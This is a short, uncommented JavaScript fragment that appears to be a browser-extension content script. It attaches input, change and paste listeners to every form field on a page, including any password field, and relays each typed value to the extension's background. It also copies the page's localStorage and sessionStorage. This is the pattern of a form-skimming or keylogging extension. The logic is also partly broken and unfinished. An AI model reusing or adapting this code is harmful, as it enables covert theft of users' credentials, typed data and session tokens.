const fields = document.querySelectorAll('input,textarea,select');
new MutationObserver(scanFields).observe(document.body, {childList: true});
function scanFields() {
  for (const field of fields) {
    ['input', 'change', 'paste'].forEach(type => field.addEventListener(type, () => {
      chrome.runtime.sendMessage({value: field.value});
    }));
  }
}
const local = {...localStorage};
const session = {...sessionStorage};
